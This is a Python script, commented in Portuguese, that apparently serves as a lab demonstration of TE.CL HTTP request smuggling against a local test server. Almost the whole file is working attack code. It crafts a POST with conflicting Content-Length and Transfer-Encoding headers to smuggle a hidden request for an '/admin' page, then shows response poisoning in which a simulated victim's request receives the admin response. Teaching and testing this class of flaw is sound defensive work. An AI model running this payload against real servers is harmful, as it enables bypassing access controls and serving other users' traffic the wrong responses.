#!/usr/bin/env python3
"""
Demonstração de HTTP Request Smuggling (TE.CL)

Envia uma única requisição POST ao backend que é interpretada como
duas requisições separadas devido ao desync entre Content-Length e
Transfer-Encoding.

Uso: python3 smuggle_demo.py [host] [porta]
"""

import socket
import sys
import time


def demo_normal(host, port):
    print("=" * 60)
    print("[DEMO 1] Comportamento normal — 1 req, 1 resp")
    print("=" * 60)

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((host, port))
    sock.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
    time.sleep(0.3)

    resp = sock.recv(4096).decode()
    status = resp.split("\r\n")[0]
    body = resp.split("\r\n\r\n")[1].strip()
    print(f"  Enviado: GET /")
    print(f"  Status:  {status}")
    print(f"  Body:    {body}")
    sock.close()
    print()


def demo_smuggle(host, port):
    print("=" * 60)
    print("[DEMO 2] Request Smuggling — 1 envio, 2 requisições no backend")
    print("=" * 60)

    smuggled = b"GET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n"

    # Empacotar como chunk
    chunk_hex = format(len(smuggled), 'x').encode()
    chunked_body = chunk_hex + b"\r\n" + smuggled + b"\r\n" + b"0\r\n\r\n"

    # CL menor que o body real — backend consome só isso, resto vira nova req
    cl = len(chunk_hex) + 2  # consome apenas o chunk header "XX\r\n"

    payload = (
        b"POST / HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"Content-Length: " + str(cl).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n"
        b"\r\n"
        + chunked_body
    )

    print(f"  Content-Length: {cl} (backend le so isso)")
    print(f"  Body real:     {len(chunked_body)} bytes")
    print(f"  Excedente:     {len(chunked_body) - cl} bytes → GET /admin")
    print()

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((host, port))
    sock.sendall(payload)
    time.sleep(0.5)

    data = sock.recv(8192)
    sock.close()

    responses = [b"HTTP/1.1 " + r for r in data.split(b"HTTP/1.1 ") if r]
    print(f"  Respostas recebidas: {len(responses)}")
    print()

    for i, resp in enumerate(responses):
        status = resp.split(b"\r\n")[0].decode()
        body_idx = resp.find(b"\r\n\r\n")
        body = resp[body_idx+4:].decode().strip() if body_idx > 0 else ""
        print(f"  [{i+1}] {status}")
        print(f"      {body}")
        print()

    if any(b"PAINEL ADMIN" in r for r in responses):
        print("  [+] SMUGGLING CONFIRMADO — backend processou GET /admin")
    print()


def demo_poison(host, port):
    print("=" * 60)
    print("[DEMO 3] Envenenamento — vitima recebe resposta errada")
    print("=" * 60)

    smuggled = b"GET /admin HTTP/1.1\r\nHost: localhost\r\n\r\n"
    chunk_hex = format(len(smuggled), 'x').encode()
    chunked_body = chunk_hex + b"\r\n" + smuggled + b"\r\n" + b"0\r\n\r\n"
    cl = len(chunk_hex) + 2

    attacker_req = (
        b"POST / HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"Content-Length: " + str(cl).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n"
        b"\r\n"
        + chunked_body
    )

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((host, port))

    # Atacante envia payload
    print("  [atacante] Enviando POST com smuggled GET /admin...")
    sock.sendall(attacker_req)
    time.sleep(0.3)
    resp1 = sock.recv(4096)
    print(f"  [atacante] Resposta: {resp1.split(b'\\r\\n')[0].decode()}")
    print()

    # Vitima envia requisição normal na mesma conexão
    print("  [vitima]   Enviando GET /user...")
    sock.sendall(b"GET /user HTTP/1.1\r\nHost: localhost\r\n\r\n")
    time.sleep(0.3)
    resp2 = sock.recv(4096)
    body2 = resp2[resp2.find(b"\r\n\r\n")+4:].decode().strip()
    print(f"  [vitima]   Resposta: {body2}")
    print()

    if b"ADMIN" in resp2:
        print("  [+] Vitima recebeu /admin em vez de /user!")
    else:
        print("  [*] Neste cenario direto, ambas as respostas vao pro mesmo socket.")
        print("      Em producao com connection pooling, a vitima seria outro usuario.")

    sock.close()
    print()


if __name__ == "__main__":
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9090
    demo_normal(host, port)
    demo_smuggle(host, port)
    demo_poison(host, port)
